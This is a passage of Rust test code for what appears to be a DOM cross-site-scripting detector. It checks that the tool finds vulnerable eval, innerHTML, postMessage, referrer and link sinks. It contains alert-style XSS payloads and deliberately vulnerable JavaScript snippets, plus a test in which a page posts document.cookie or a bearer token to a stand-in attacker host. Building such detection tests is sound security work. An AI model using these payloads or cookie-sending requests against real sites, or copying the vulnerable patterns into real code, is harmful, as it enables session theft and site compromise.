            "if (e.origin === 'https://b.test') p.innerHTML = e.data",
            &[],
        ),
        (
            "if (window.is) p.innerHTML = e.data; else is = e.data === 'first'",
            &[(r#""first""#, PLAIN), (r#""I""#, PLAIN)],
        ),
    ] {
        let script = format!("onmessage = e => {{ {listener} }};");
        let explorer = solved(&store, &script, VISIT);
        let found: Vec<_> = explorer.findings.iter().map(|of| &of.steps[1..]).collect();
        // Which of the attacks it was is no matter.
        let said = format!("{found:?}");
        let number = said
            .split("alert(")
            .nth(1)
            .and_then(|of| of.split(')').next());
        let image = format!("<img src=x: onerror=alert({})>", number.unwrap_or_default());
        let post = |(data, from): &(&str, &str)| Step::Post {
            data: data.replace('I', &image),
            from: (*from).to_owned(),
        };
        let posts: Vec<_> = posts.iter().map(post).collect();
        let is_as_stated = match &found[..] {
            [] => posts.is_empty(),
            [one] => **one == posts[..],
            _ => false,
        };
        if !is_as_stated {
            let gaps: Vec<_> = explorer.ended.iter().filter_map(|end| end.gap).collect();
            wrong.push(format!(
                "{script}: {found:?} {:?} {gaps:?}",
                explorer.unsought()
            ));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What a group of a match holds, whatever stands where it lies in the text at hand: compared with a text, one of a table's, by itself in another
/// match, and the reader of a query that is copied from page to page, of which `results[2]` takes no part, is empty or has the value.
#[test]
fn a_group_of_a_match_leads_there() {
    const READER: &str = r#"const of = name => {
        const at = new RegExp('[?&]' + name.replace(/[\[\]]/g, '\\$&') + '(=([^&#]*)|&|#|$)').exec(location.href);
        if (!at) return null;
        if (!at[2]) return '';
        return decodeURIComponent(at[2].replace(/\+/g, ' '));
    };"#;
    const EVERY: &str = r"const all = {}, at = location.hash.replace(/^[#?]/, '').match(/([^=\/&]+)=([^&]+)/g);
        for (const one of at || []) { const b = one.match(/([^=]+)=(.*)/); all[b[1]] = decodeURIComponent(b[2]); }";
    const HASH: &str = r"const m = location.hash.match(/^#(\w+)=(.*)$/);";
    let store = renderer_page::asked_store();
    let mut wrong = Vec::new();
    for (script, set) in [
        (
            format!("{HASH} if (m && m[1] === 'go') eval(m[2])"),
            "#go=alert(1)",
        ),
        (
            format!("{HASH} if (m && m[1] === 'goto') eval(m[2])"),
            "#goto=alert(1)",
        ),
        (
            format!(
                "{HASH} const run = {{ go: eval, stop: print }}; if (m && m[1] in run) run[m[1]](m[2])"
            ),
            "#go=alert(1)",
        ),
        (format!("{EVERY} if (all.go) eval(all.go)"), "#go=alert(1)"),
        (
            format!("{EVERY} if (all.go) eval(decodeURIComponent(all.go))"),
            "#go=alert(1)",
        ),
        (
            format!("{READER} if (of('go')) eval(of('go'))"),
            "?go=alert(1)",
        ),
        // A text in the place of a pattern.
        (
            "const at = location.hash.replace('#', ''); if (at.startsWith('go')) eval(at.slice(2))"
                .to_owned(),
            "#goalert(1)",
        ),
    ] {
        let explorer = solved(&store, &script, VISIT);
        let found = explorer.findings.first();
        let found = found.map(|of| (of.sink, &of.set[..]));
        // Which of the attacks it was is no matter.
        let is_it = |text: &str| {
            let text = text.replace("%28", "(").replace("%29", ")");
            let number = text.split("alert(").nth(1)?.split(')').next()?;
            let text = text.replace(&format!("alert({number})"), "alert(1)");
            // Behind the page's own parameters.
            let text = text.replace("?q=1&", "?");
            Some(text.trim_end_matches("//") == set)
        };
        if !matches!(found, Some((Sink::Eval, [(_, text)])) if is_it(text) == Some(true)) {
            wrong.push(format!("{script}: {found:?} {:?}", explorer.unsought()));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A parameter that a pattern asks for is the same to the search whether the address that was opened has none, a short one or a long one. Of two with one
/// name the page takes the first or the last, and one that takes no part is none that is empty.
#[test]
fn a_parameter_is_sought_whatever_the_opened_address_has() {
    const FORM: &str = "const of = name => new URLSearchParams(location.hash.slice(1)).get(name);";
    const FIRST: &str = r"const m = /[#&]p=([^&]*)/.exec(location.hash), of = () => m && m[1];";
    const LAST: &str =
        r"let last = null; for (const m of location.hash.matchAll(/[#&]p=([^&]*)/g)) last = m[1];";
    let store = renderer_page::asked_store();
    let mut wrong = Vec::new();
    for (script, is_found) in [
        (format!("{FORM} if (/^go/.test(of('p'))) eval(of('v'))"), true),
        (format!("{FORM} if (/^go:/.test(of('p'))) eval(of('p').slice(3))"), true),
        (format!(r"{FORM} if (/^go:\w*$/.test(of('p'))) eval(of('p').slice(3))"), false),
        (
            format!("{FORM} const p = of('p'); if (p && p.split('.')[0] === 'go') eval(p.split('.')[1])"),
            true,
        ),
        (format!("{FIRST} if (/^go:/.test(of())) eval(of().slice(3))"), true),
        (format!("{FIRST} if (/^go:$/.test(of())) eval(of().slice(3))"), false),
        (format!("{LAST} if (last && last.startsWith('go')) eval(last.slice(2))"), true),
        (
            r"const m = /^#go(=([^&]+))?$/.exec(location.hash); if (m && m[2] !== undefined) eval(m[2])".to_owned(),
            true,
        ),
        (
            r"const m = /^#go(=(\w*))?$/.exec(location.hash); if (m && !m[2]) eval(m[0].slice(3))".to_owned(),
            false,
        ),
    ] {
        for hash in ["", "#p", "#p=a", "#p=go:abcdef", "#p=a&v=b"] {
            let visit = [("location.hash", hash)];
            let explorer = solved(&store, &script, &visit);
            if explorer.findings.is_empty() == is_found {
                let found = &explorer.findings;
                wrong.push(format!("{hash:?} {script}: {found:?} {:?}", explorer.unsought()));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What a page asks again of the units that it asked before has the answer that they had: it is asked no more. Another address has other units, and another
/// question of the same ones is another question.
#[test]
fn what_is_asked_of_other_units_is_asked_again() {
    const OF: &str = "const of = name => new URLSearchParams(location.hash.slice(1)).get(name);";
    let store = renderer_page::asked_store();
    for (script, expected) in [
        (
            "of('p'); of('p'); if (of('p') === 'go') eval(of('v'))",
            Some("#p=go&v="),
        ),
        (
            "const v = of('v'), is = of('p') === 'go'; history.replaceState(null, '', '#p=b'); if (is && of('p') === 'b') eval(v)",
            Some("p=go"),
        ),
        (
            "const v = of('v'), is = of('p') === 'go'; history.replaceState(null, '', '#p=b'); if (is && of('p') === 'go') eval(v)",
            None,
        ),
        (
            "const v = of('v'), is = of('p') === 'go'; location.hash = '#p=b'; if (is && of('p') === 'b') eval(v)",
            Some("p=go"),
        ),
        (
            "const v = of('v'), is = of('p') === 'go'; location.hash = '#p=x' + of('q'); if (is && of('p') === 'xy') eval(v)",
            Some("q=y"),
        ),
        (
            "if (/^go/.test(of('p')) && !/^go$/.test(of('p')) && of('p') !== 'goa') eval(of('v'))",
            Some("p=go"),
        ),
        (
            "if (/^go/.test(of('p')) && !/^go/.test(of('p'))) eval(of('v'))",
            None,
        ),
    ] {
        let visit = [("location.href", "https://a.test/p"), ("location.hash", "")];
        let explorer = solved(&store, &format!("{OF} {script}"), &visit);
        let found: Vec<_> = explorer.findings.iter().map(|of| &of.set[0].1).collect();
        match expected {
            Some(expected) => assert!(
                found.first().is_some_and(|of| of.contains(expected)),
                "{script}: {found:?} {:?}",
                explorer.unsought()
            ),
            None => assert!(found.is_empty(), "{script}: {found:?}"),
        }
    }
}

/// What runs where the person clicks: the listeners of what they click and of what that stands in, and what the element does by itself. What
/// no pointer comes to is clicked by its key, if it has one.
#[test]
fn a_click_of_the_person_runs() {
    let store = renderer_page::asked_store();
    let link = "javascript:alert(1)//";
    let mut wrong = Vec::new();
    for (script, sink, set, on, key) in [
        (
            "var a = document.createElement('a'); a.href = text; a.append('a'); p.append(a)",
            Sink::Link,
            link,
            "#p > a:nth-of-type(1)",
            None,
        ),
        (
            "var a = document.createElement('a'); a.href = text; p.append(a)",
            Sink::Link,
            link,
            "#p > a:nth-of-type(1)",
            Some(Key::Enter),
        ),
        (
            "p.innerHTML = '<b onclick=\"' + text.replace(/[<>\"\\s]/g, '') + '\">b</b>'",
            Sink::Handler,
            "alert(1)",
            "#p > b:nth-of-type(1)",
            None,
        ),
        (
            "p.innerHTML = '<input type=checkbox style=pointer-events:none>'; p.firstChild.onclick = () => eval(text)",
            Sink::Eval,
            "alert(1)",
            "#p > input:nth-of-type(1)",
            Some(Key::Space),
        ),
        (
            "p.innerHTML = '<div style=overflow:hidden;height:0><button>b</button></div>'; p.onclick = () => eval(text)",
            Sink::Eval,
            "alert(1)",
            "#p > div:nth-of-type(1) > button:nth-of-type(1)",
            Some(Key::Enter),
        ),
        (
            "p.innerHTML = '<div style=height:9999px></div><b>b</b>'; p.lastChild.onclick = () => eval(text)",
            Sink::Eval,
            "alert(1)",
            "#p > b:nth-of-type(1)",
            None,
        ),
        (
            "p.innerHTML = '<form id=f><input type=submit></form>'; document.forms[0].action = text",
            Sink::Form,
            link,
            "#f > input:nth-of-type(1)",
            None,
        ),
        (
            "p.innerHTML = '<b></b><button></button>'; document.onclick = e => { if (e.isTrusted) eval(text) }",
            Sink::Eval,
            "alert(1)",
            "#p > button:nth-of-type(1)",
            None,
        ),
        (
            "p.onmousedown = () => { p.innerHTML = '<i>i</i>'; p.firstChild.onclick = () => eval(text) }",
            Sink::Eval,
            "alert(1)",
            "#p > i:nth-of-type(1)",
            None,
        ),
    ] {
        let script = format!("var text = name; {script}");
        let explorer = solved(&store, &script, VISIT);
        let found: Vec<_> = explorer.findings.iter().collect();
        let on = on.to_owned();
        let click = key.map_or(Step::Click { on: on.clone() }, |key| Step::Press {
            on,
            key,
        });
        let is_as_stated = match &found[..] {
            [one] => {
                // Which attack it was is not said.
                let text = one.set[0].1.replace(['1', '2', '3', '4'], "1");
                one.sink == sink && text == set && one.steps.last() == Some(&click)
            }
            _ => false,
        };
        if !is_as_stated {
            let gaps: Vec<_> = explorer.ended.iter().filter_map(|end| end.gap).collect();
            wrong.push(format!(
                "{script}: {found:?} {:?} {gaps:?} {:?}",
                explorer.unsought(),
                explorer.threw
            ));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A pointer comes to what is in a drawing, and to an element that shows nothing its key.
#[test]
fn what_is_in_a_drawing_is_clicked() {
    let store = renderer_page::asked_store();
    let link = "p.innerHTML = '<svg><a>TEXT</a></svg>'; var a = p.querySelector('a');";
    let (text, handler) = (
        "<text y=20>b</text>",
        "a.onclick = () => eval(text)".to_owned(),
    );
    let far = "<path d=M0,90H200V100H0Z fill=none stroke=red />";
    for (script, is_key) in [
        (
            link.replace("TEXT", text) + "a.setAttribute('href', name)",
            false,
        ),
        (
            link.replace("TEXT", text)
                + "a.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', name)",
            false,
        ),
        (
            link.replace("TEXT", "") + "a.setAttribute('href', name)",
            true,
        ),
        (link.replace("TEXT", far) + &handler, false),
        (
            link.replace(
                "TEXT",
                "<foreignObject width=50 height=50><b>b</b></foreignObject>",
            ) + &handler,
            false,
        ),
    ] {
        let explorer = solved(&store, &format!("var text = name; {script}"), VISIT);
        let steps: Vec<_> = explorer.findings.iter().map(|of| &of.steps[..]).collect();
        let is_so = match steps[..] {
            [[.., Step::Press { key, .. }]] => is_key && *key == Key::Enter,
            [[.., Step::Click { .. }]] => !is_key,
            _ => false,
        };
        assert!(is_so, "{script}: {steps:?} {:?}", explorer.unsought());
    }
}

/// What nobody can click is no finding, and is said.
#[test]
fn what_nobody_can_click_is_said() {
    let store = renderer_page::asked_store();
    for (script, on) in [
        ("p.innerHTML = '<div></div>'", "div"),
        ("p.innerHTML = '<b hidden>b</b>'", "b"),
        ("p.innerHTML = '<b style=visibility:hidden>b</b>'", "b"),
        ("p.innerHTML = '<b inert>b</b>'", "b"),
        (
            "p.innerHTML = '<b>b</b><div style=position:fixed;inset:0></div>'",
            "b",
        ),
        ("p.innerHTML = '<a href=x tabindex=-1></a>'", "a"),
    ] {
        let script = format!("var text = name; {script}; p.firstChild.onclick = () => eval(text)");
        let explorer = solved(&store, &script, VISIT);
        let said = (
            "a click does something at an element that neither a pointer nor the keys come to"
                .to_owned(),
            format!("#p > {on}:nth-of-type(1)"),
        );
        let found = &explorer.findings;
        assert!(found.is_empty(), "{script}: {found:?}");
        let unsought = explorer.unsought();
        assert!(unsought.contains(&said), "{script}: {unsought:?}");
    }
}

/// The address of the page that opened this one, which that has sent whole.
#[test]
fn an_address_that_a_page_came_from_runs() {
    let store = renderer_page::asked_store();
    let script = "if (document.referrer !== '') p.innerHTML = unescape(document.referrer);";
    let explorer = solved(&store, script, VISIT);
    let steps: Vec<_> = explorer.findings.iter().map(|of| &of.steps[..]).collect();
    let [[Step::Open { referrer, .. }]] = steps[..] else {
        panic!("one finding: {steps:?} {:?}", explorer.unsought());
    };
    let opened_from = "https://attacker.test/%3Cimg%20src=x:%20onerror=alert(2)%3E";
    assert_eq!(referrer.as_deref(), Some(opened_from));
}

/// An address that the page asks a server at is the attacker's server's, and so is what comes from there.
#[test]
fn a_reply_of_the_attackers_server_runs() {
    let store = renderer_page::asked_store();
    for script in [
        "fetch(name).then(r => r.text()).then(t => { p.innerHTML = t })",
        "fetch(name).then(r => r.json()).then(t => { p.innerHTML = t.html })",
        "var x = new XMLHttpRequest; x.open('GET', name); x.onload = () => { p.innerHTML = x.responseText }; x.send()",
    ] {
        let visit = [VISIT, &[("location.href", "https://a.test/p")]].concat();
        let explorer = solved(&store, script, &visit);
        let [runs] = &explorer.findings[..] else {
            panic!(
                "{script}: {:?} {:?}",
                explorer.findings,
                explorer.unsought()
            );
        };
        // That the page asks there is no finding.
        let mut asks = explorer.attacked.iter();
        let is_it = |of: &Attacked| {
            (&*of.sent.method, &*of.sent.address) == ("GET", "https://attacker.test/")
        };
        assert!(asks.any(is_it), "{:?}", explorer.attacked);
        assert_eq!((runs.sink, &runs.request), (Sink::InnerHtml, &None));
        let [
            Step::Serve {
                address,
                body,
                method: _,
            },
            Step::Open { name, .. },
        ] = &runs.steps[..]
        else {
            panic!("{script}: {runs:?}");
        };
        assert_eq!(address, "https://attacker.test/");
        assert!(body.contains("onerror=alert("), "{body}");
        assert_eq!(name.as_deref(), Some("https://attacker.test/"));
    }
}

/// A request to the attacker's server is a finding by itself where it brings them what the page alone has, and only there.
#[test]
fn a_request_that_brings_a_token_is_a_finding() {
    let store = renderer_page::asked_store();
    for (options, is_one) in [
        ("{ headers: { Authorization: 'Bearer t1' } }", true),
        ("{ method: 'POST', body: document.cookie }", true),
        ("{ headers: { 'X-Client': 'web' } }", false),
    ] {
        let markup = format!("<!doctype html><body><script>fetch(name, {options})</script>");
        let visit = [VISIT, &[("location.href", "https://a.test/p")]].concat();
        let visit = Visit {
            cookies: &["a=1"],
            ..Visit::of(&visit)
        };
        let mut explorer = Explorer::new(&store, &markup, &visit);
        for _ in 0..100 {
            explorer.turn(1000);
            for ask in explorer.asks() {
                explorer.came(ask.number, Came::Unsent);
            }
        }
        let sinks: Vec<Sink> = explorer.findings.iter().map(|of| of.sink).collect();
        let expected = if is_one { &[Sink::Request][..] } else { &[] };
        assert_eq!(sinks, expected, "{options}");
    }
}

/// An address is a program itself: a label and a comment, which a line break ends.
#[test]
fn a_program_stands_behind_what_the_text_begins_with() {
    let store = renderer_page::asked_store();
    let script = "if (document.referrer !== '') eval(unescape(document.referrer));";
    let explorer = solved(&store, script, VISIT);
    let steps: Vec<_> = explorer.findings.iter().map(|of| &of.steps[..]).collect();
    let [[Step::Open { referrer, .. }]] = steps[..] else {
        panic!("one finding: {steps:?} {:?}", explorer.unsought());
    };
    let opened_from = "https://attacker.test/%0Aalert(2)//";
    assert_eq!(referrer.as_deref(), Some(opened_from));
}

/// A page whose text cannot leave its path is not attacked, and one that nobody could attack says so.
#[test]
fn what_is_not_sought_is_said() {
    let store = renderer_page::asked_store();
    let of = |script: &str| {
        let explorer = solved(&store, script, VISIT);
        assert!(explorer.findings.is_empty(), "{script}");
        explorer.unsought()
    };
    let one = |what: &str, on: &str| [(what.to_owned(), on.to_owned())];
    let load = "var s = document.createElement('script'); s.src = '/p/' + name; p.append(s);";
    assert_eq!(of(load), []);
    let framed = "var f = document.createElement('iframe'); f.src = name.slice(0, 5); p.append(f);";
    assert_eq!(of(framed), []);
    let comes =
        "an attacker's text comes to where a program could run, and none was found that does";
    let found = of("p.innerHTML = name.toUpperCase()");
    assert_eq!(found, one(comes, "innerHTML"));
    let hears = "the page hears what only a person does, and the solver cannot do it";
    let found = of("p.onkeydown = print; p.onclick = print");
    assert_eq!(found, one(hears, "keydown"));
}

/// Who posts to a page opened it: the page has an opener and hears of who the message is. One that listens without an opener alone hears none of that.
#[test]
fn who_posts_to_a_page_opened_it() {
    let store = renderer_page::asked_store();
    let own = "const own = document.createElement('iframe'); document.documentElement.append(own);";
    for (script, count) in [
        (
            "if (window.opener) onmessage = e => eval(e.data)".to_owned(),
            1,
        ),
        (
            "if (!window.opener) onmessage = e => eval(e.data)".to_owned(),
            0,
        ),
        (
            "onmessage = e => { if (opener) eval(e.data) }".to_owned(),
            1,
        ),
        (
            "onmessage = e => { if (!opener) eval(e.data) }".to_owned(),
            0,
        ),
        (
            "onmessage = e => { e.source.postMessage('ready', '*'); eval(e.data) }".to_owned(),
            1,
        ),
        (
            "onmessage = e => { if (e.source === opener) eval(e.data) }".to_owned(),
            1,
        ),
        (
            format!(
                "{own} onmessage = e => {{ if (e.source === own.contentWindow) eval(e.data) }}"
            ),
            0,
        ),
    ] {
        let explorer = solved(&store, &script, VISIT);
        assert_eq!(
            explorer.findings.len(),
            count,
            "{script}: {:?}",
            explorer.findings
        );
    }
    // Without a message the steps say that the attacker's page opens it, since a person who comes by themself has no opener.
    let explorer = solved(
        &store,
        "if (opener) eval(decodeURIComponent(location.hash.slice(1)))",
        VISIT,
    );
    let steps: Vec<_> = explorer.findings.iter().map(|of| &of.steps[..]).collect();
    let [[Step::Open { is_opener, .. }]] = steps[..] else {
        panic!("{steps:?}")
    };
    assert!(is_opener);
}

/// What a page does with a text before it comes to a sink, each beside one that differs in a single fact and is none: the pages of testing/findings.
#[test]
fn what_a_page_does_with_a_text_before_a_sink() {
    for (markup, count) in [
        (
            include_str!("../../../testing/findings/pages/query-split.html"),
            1,
        ),
        (
            include_str!("../../../testing/findings/pages/query-split-raw.html"),
            0,
        ),
        (
            include_str!("../../../testing/findings/pages/name-twice.html"),
            1,
        ),
        (
            include_str!("../../../testing/findings/pages/name-twice-encoded.html"),
            0,
        ),
        (
            include_str!("../../../testing/findings/pages/hash-compared.html"),
            1,
        ),
        (
            include_str!("../../../testing/findings/pages/hash-compared-kept.html"),
            0,
        ),
        // It parts the text at a letter of the attack's.
        (
            "<p id=p></p><script>p.innerHTML = decodeURIComponent(location.hash.split('r')[0].slice(1))</script>",
            1,
        ),
    ] {
        let found = findings(markup);
        assert_eq!(found.len(), count, "{markup}: {found:?}");
        assert!(
            found.iter().all(|of| fires(markup, of)),
            "{markup}: {found:?}"
        );
    }
}
